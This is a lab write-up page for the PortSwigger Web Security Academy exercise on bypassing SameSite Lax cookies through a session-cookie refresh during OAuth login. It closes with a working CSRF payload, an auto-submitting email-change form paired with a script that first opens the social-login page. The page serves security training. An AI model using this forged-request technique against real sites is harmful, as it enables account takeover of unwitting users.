---
title: "SameSite Lax Bypass via Cookie Refresh | PortSwigger"
description: >-
  SameSite Lax Bypass via Cookie Refresh notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: repeat
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# SameSite Lax Bypass via Cookie Refresh

### SameSite Lax Bypass via Cookie Refresh

{% embed URL="https://portswigger.net/web-security/CSRF/bypassing-samesite-restrictions/lab-samesite-strict-bypass-via-cookie-refresh" %}

The email modification function of the application is vulnerable to a CSRF attack. The goal of the lab is to force the change of email address of a victim user by hosting the demonstration on the provided exploit server.

<figure><img src="../../.gitbook/assets/image (374).png" alt="" width="563"><figcaption></figcaption></figure>

The lab supports OAuth authentication via an external provider. You can connect with the given identifier (`wiener:peter`). During the authentication process, a different domain page is used for OAuth identification.

<figure><img src="../../.gitbook/assets/image (373).png" alt="" width="553"><figcaption></figcaption></figure>

`You have successfully logged in with your social media account`

* After connecting via the social provider, the answer contains an authentication cookie whose `SameSite` attribute is set to `Lax`.

<figure><img src="../../.gitbook/assets/image (375).png" alt=""><figcaption></figcaption></figure>

If you log out and then restart the authentication stream without retagging the password, the session is reset: a **new** session cookie is issued.

* → In practice, this means that if a user clicked on "logout", they will have to click again on " login" to be redirected to the site and retrieve the new session cookie.
* Thanks to this cookie "refresh" behavior during authentication via the third-party domain, it is possible to consider a sequence where an initial request to the authentication page allows to recover/establish the session cookie, then a second action (client side) triggers the request that modifies the email in the user account.

```html
<form class="login-form" name="change-email-form"
      action="https://0a6100a60304c671804803f0005200d7.web-security-academy.net/my-account/change-email"
      method="POST">
  <input type="hidden" name="email" value="hacked@byjordan" />
</form>

<script>
  window.open("https://0a6100a60304c671804803f0005200d7.web-security-academy.net/social-login", "_blank");
  setTimeout("document.forms['change-email-form'].submit()", 5000);
</script>
```
